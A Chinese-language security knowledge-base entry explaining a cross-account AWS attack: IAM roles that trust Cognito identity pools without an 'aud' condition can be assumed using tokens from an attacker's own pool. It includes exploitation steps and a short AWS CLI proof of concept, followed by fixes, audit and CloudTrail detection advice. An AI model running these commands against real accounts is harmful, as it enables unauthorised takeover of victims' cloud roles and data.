---
id: cloud-cloud-iam-cognito-trust-policy-missing-aud-cross-account-assume
title: AWS Cognito 角色信任策略缺 aud 条件：攻击者自有身份池经 AssumeRoleWithWebIdentity 跨账号扮演受害角色
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: cognito-identity-pool-missing-aud-cross-account-assume-role
tags:
- cloud
- aws
- cognito
- iam
- assume-role
- confused-deputy
- trust-policy
- cross-account
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1100
  verified_at: '2026-12-13T01:23:48+08:00'
  notes: 已对照原文5.2节与40-42号图核对，缺aud/仅amr的信任策略经AssumeRoleWithWebIdentity跨账号代入机制一致；留空affected_versions正确
url: /docs/cloud/cloud-iam/cloud-cloud-iam-cognito-trust-policy-missing-aud-cross-account-assume/
draft: false
kb_aliases:
- Cognito 混淆代理人
- 身份池信任策略缺 aud
- AssumeRoleWithWebIdentity 跨账号
- Cognito Identity Pool 提权
- amplified exposure
---

## 一句话结论

当受害 AWS 账号的 IAM 角色信任策略允许联邦主体 `cognito-identity.amazonaws.com`，但 `Condition` 未绑定 `cognito-identity.amazonaws.com:aud`（或只绑了 `amr`）时，攻击者可用自己账号下 Cognito 身份池签发的 IdToken/访客身份直接调用 `sts:AssumeRoleWithWebIdentity` 并传入受害角色 ARN，跨账号取得该角色临时凭据；该 API 不会校验传入的角色 ARN 是否属于 token 所在身份池的账号，缺少 `aud` 条件时 IAM 也无从比对身份池归属。

## 原理

- **Cognito 身份池到 IAM 角色的映射**：身份池把已认证或匿名用户映射到租户 IAM 角色，映射关系写在角色的信任策略里；策略中的 `Condition` 是唯一能约束“哪个身份池的 token 可以使用该角色”的地方。
- **安全配置**：`StringEquals: {"cognito-identity.amazonaws.com:aud": "<身份池ID>"}` 限定只有该身份池签发的 token 可代入角色，`ForAnyValue:StringLike: {"...:amr": "authenticated"}` 再限定用户类型。
- **不安全配置**：完全没有 `Condition`，或只保留 `amr=unauthenticated`/`amr=authenticated`。此时 IAM 只验证 token 由 Cognito 服务签发、`amr` 声明匹配，不验证 token 属于哪个身份池——攻击者自己身份池签发的 token 同样满足条件。
- **绕过跨账号 PassRole 限制**：`cognito-identity set-identity-pool-roles` 引用其他账号的角色会报 `Cross-account pass role is not allowed`；但 Cognito Basic (classic) authflow 的最后一步是直接调用 `sts:AssumeRoleWithWebIdentity(roleArn, webIdentityToken)`，攻击者可在自己的身份池认证后，用该 API 指定受害角色 ARN，从而绕过 set-identity-pool-roles 的同账号校验。
- **常见来源**：AWS Amplify 删除认证组件后会把 auth/unauth 角色信任策略改写成无 `Condition` 的形态；2019-08-08 之前 Amplify CLI 的默认配置只有 `amr=authenticated`，都属于可被本手法利用的不安全策略。

## 触发条件

- 目标角色的信任策略 Principal 为 `Federated: cognito-identity.amazonaws.com`，且缺少 `cognito-identity.amazonaws.com:aud` 条件（无 Condition / 仅 amr）；
- 攻击者拥有自己的 AWS 账号，可在其中创建 Cognito 身份池并获得 IdToken（匿名访客或任意登录用户，取决于 `amr` 条件）；
- 攻击者知道或能枚举到受害角色 ARN；
- 角色权限决定最终危害（只读角色则仅数据泄露，管理员角色则接管账号）。

## 利用步骤

1. 获取目标角色 ARN（公开信息、前端配置、日志或其他泄露渠道）。
2. 在攻击者账号创建 Cognito 身份池：若策略只限定 `amr=unauthenticated`，直接 `GetId` + `GetOpenIdToken` 拿访客 token；若限定 `amr=authenticated`，先在攻击者身份池创建用户并登录，再 `initiate-auth`/`respond-to-auth-challenge` 后获取 IdToken。
3. 用攻击者池的 token 调用 STS：
   `aws sts assume-role-with-web-identity --role-arn <受害角色ARN> --role-session-name poc --web-identity-token <攻击者IdToken>`
4. 用返回的临时凭据访问受害账号资源，按角色权限评估影响。

## PoC

原文未给出完整命令，以下为按机制构造的最小示例（使用攻击者自有身份池的匿名身份）：

```bash
# 1) 在攻击者账号的匿名身份池取 IdToken
ID=$(aws cognito-identity get-id --identity-pool-id us-east-1:<attacker-pool-id> \
      --region us-east-1 --query IdentityId --output text)
TOKEN=$(aws cognito-identity get-open-id-token --identity-id "$ID" \
      --region us-east-1 --query Token --output text)

# 2) 直接代入受害账号角色（name 条件缺 aud 时成立）
aws sts assume-role-with-web-identity \
  --role-arn arn:aws:iam::<victim-account-id>:role/<role-name> \
  --role-session-name poc --web-identity-token "$TOKEN"
```

`amr=authenticated` 场景需先用攻击者池的用户登录获取 IdToken 再执行第 2 步。PoC 未在本机执行。

## 变体与关联

- **无 Condition**：`amr` 完全不受限，匿名访客 token 即可。
- **仅 `amr=unauthenticated`**：与无 Condition 等效，拿攻击者池的访客身份即可利用。
- **仅 `amr=authenticated`**：需在攻击者池中有任意已认证用户，多一步登录。
- **Amplify 遗留配置**：删除认证组件后自动生成无 Condition 信任策略；旧版 CLI 默认生成仅 `amr=authenticated` 的策略，是公开案例中的主要载体。
- **与 [[cloud-cloud-iam-cognito-unauth-userpool-lambda-ssrf-env]] 的差异**：该卡利用受害方自身开放的匿名身份池取临时凭据再打 Lambda SSRF；本卡是利用受害角色的信任策略缺陷，从攻击者自建身份池跨账号代入，入口与前提不同。
- **关联**：[[cloud-cloud-iam-aws-dangerous-permission-privesc]]（拿到角色后的权限利用）。

## 检测与防御

- **策略修复**：所有联邦到 `cognito-identity.amazonaws.com` 的角色信任策略必须包含 `StringEquals: {"cognito-identity.amazonaws.com:aud": "<本账号身份池ID>"}`；仅设置 `amr` 不构成身份池归属校验。
- **审计**：定期扫描 IAM 角色信任策略中含 `cognito-identity` 却无 `aud` 条件的项；检查 Amplify 项目删除认证组件后的残留角色。
- **监控**：CloudTrail 告警 `AssumeRoleWithWebIdentity` 中角色 ARN 与调用方身份池不属于同一账号的情况；关注来自陌生身份池 ID 的 token 声明。
- **边界**：即使条件完整，也要最小化角色权限，避免角色本身具备跨服务或 IAM 管理能力。
